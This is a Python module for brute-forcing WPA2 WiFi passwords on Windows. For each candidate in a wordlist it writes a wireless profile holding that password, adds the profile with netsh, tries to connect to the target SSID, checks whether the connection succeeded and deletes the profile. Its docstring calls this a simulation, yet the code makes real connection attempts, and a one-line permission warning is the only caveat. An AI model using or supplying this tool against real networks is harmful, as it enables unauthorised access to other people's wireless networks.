"""
WiFi brute force attack module.

This module provides the core brute force functionality for testing
WiFi network passwords. It simulates connection attempts to target networks.
"""

import time
import subprocess
from typing import List, Dict, Optional
import sys


class WiFiBruteForcer:
    """
    WiFi password brute force testing engine.
    
    This class manages the brute force attack process, attempting to connect
    to a target WiFi network using a list of passwords.
    
    ⚠️ WARNING: Only use on networks you own or have explicit permission to test.
    """
    
    def __init__(self, ssid: str, delay: float = 1.0, 
                 timeout: int = 10, verbose: bool = False):
        """
        Initialize the brute forcer.
        
        Args:
            ssid: Target network SSID
            delay: Delay between attempts in seconds (default: 1.0)
            timeout: Connection timeout in seconds (default: 10)
            verbose: Enable verbose output (default: False)
        """
        self.ssid = ssid
        self.delay = delay
        self.timeout = timeout
        self.verbose = verbose
        self.attempts = 0
        self.start_time = 0
        self.found_password = None
    
    def start(self, passwords: List[str]) -> Dict:
        """
        Start the brute force attack.
        
        Args:
            passwords: List of passwords to test
            
        Returns:
            Dict: Result dictionary containing:
                - success (bool): Whether password was found
                - password (str): Found password (if success=True)
                - attempts (int): Number of attempts made
                - time_elapsed (float): Total time in seconds
        """
        self.start_time = time.time()
        self.attempts = 0
        self.found_password = None
        
        total_passwords = len(passwords)
        
        for idx, password in enumerate(passwords, 1):
            self.attempts += 1
            
            # Display progress
            if self.verbose or idx % 10 == 0 or idx == 1:
                self._print_progress(idx, total_passwords, password)
            
            # Attempt connection
            if self._try_password(password):
                self.found_password = password
                elapsed_time = time.time() - self.start_time
                
                return {
                    'success': True,
                    'password': password,
                    'attempts': self.attempts,
                    'time_elapsed': elapsed_time
                }
            
            # Delay between attempts
            if idx < total_passwords:
                time.sleep(self.delay)
        
        # No password found
        elapsed_time = time.time() - self.start_time
        return {
            'success': False,
            'password': None,
            'attempts': self.attempts,
            'time_elapsed': elapsed_time
        }
    
    def _try_password(self, password: str) -> bool:
        """
        Attempt to connect to WiFi network with given password.
        
        Args:
            password: Password to test
            
        Returns:
            bool: True if connection successful, False otherwise
        """
        try:
            # Create temporary WiFi profile
            profile_name = f"wifi_brute_temp_{int(time.time())}"
            
            # Create XML profile configuration
            profile_xml = self._create_wifi_profile(profile_name, password)
            
            # Save profile to temp file
            profile_path = f"{profile_name}.xml"
            with open(profile_path, 'w', encoding='utf-8') as f:
                f.write(profile_xml)
            
            try:
                # Add profile
                subprocess.run(
                    ['netsh', 'wlan', 'add', 'profile', f'filename={profile_path}'],
                    capture_output=True,
                    timeout=5,
                    check=False
                )
                
                # Try to connect
                result = subprocess.run(
                    ['netsh', 'wlan', 'connect', f'name={profile_name}'],
                    capture_output=True,
                    text=True,
                    timeout=self.timeout,
                    check=False
                )
                
                # Wait a moment for connection
                time.sleep(2)
                
                # Check if connected
                if self._is_connected():
                    # Disconnect after successful test
                    subprocess.run(
                        ['netsh', 'wlan', 'disconnect'],
                        capture_output=True,
                        timeout=5,
                        check=False
                    )
                    return True
                
            finally:
                # Clean up: delete profile
                subprocess.run(
                    ['netsh', 'wlan', 'delete', 'profile', f'name={profile_name}'],
                    capture_output=True,
                    timeout=5,
                    check=False
                )
                
                # Delete temp file
                try:
                    import os
                    if os.path.exists(profile_path):
                        os.remove(profile_path)
                except:
                    pass
            
        except subprocess.TimeoutExpired:
            pass
        except Exception:
            pass
        
        return False
    
    def _create_wifi_profile(self, profile_name: str, password: str) -> str:
        """
        Create WiFi profile XML configuration.
        
        Args:
            profile_name: Name for the WiFi profile
            password: WiFi password
            
        Returns:
            str: XML profile configuration
        """
        xml = f'''<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{profile_name}</name>
    <SSIDConfig>
        <SSID>
            <name>{self.ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>'''
        return xml
    
    def _is_connected(self) -> bool:
        """
        Check if currently connected to target network.
        
        Returns:
            bool: True if connected to target SSID, False otherwise
        """
        try:
            result = subprocess.run(
                ['netsh', 'wlan', 'show', 'interfaces'],
                capture_output=True,
                text=True,
                timeout=5,
                check=False
            )
            
            # Check if connected to our target SSID
            for line in result.stdout.split('\n'):
                if 'SSID' in line and self.ssid in line:
                    # Also check state is connected
                    if 'State' in result.stdout and 'connected' in result.stdout.lower():
                        return True
            
        except:
            pass
        
        return False
    
    def _print_progress(self, current: int, total: int, password: str):
        """
        Print progress information.
        
        Args:
            current: Current attempt number
            total: Total number of passwords
            password: Current password being tested
        """
        percentage = (current / total) * 100
        elapsed = time.time() - self.start_time
        
        # Calculate ETA
        if current > 0:
            avg_time_per_attempt = elapsed / current
            remaining_attempts = total - current
            eta = avg_time_per_attempt * remaining_attempts
            eta_str = f"{int(eta)}s"
        else:
            eta_str = "calculating..."
        
        # Display password (truncate if too long)
        display_pass = password if len(password) <= 30 else password[:27] + "..."
        
        print(f"\r[{current}/{total}] ({percentage:.1f}%) "
              f"Testing: {display_pass:<30} | "
              f"Elapsed: {int(elapsed)}s | ETA: {eta_str}",
              end='', flush=True)
        
        # Print newline in verbose mode
        if self.verbose:
            print()
    
    def stop(self):
        """Stop the brute force attack (for future implementation)."""
        # Placeholder for future graceful stop implementation
        pass
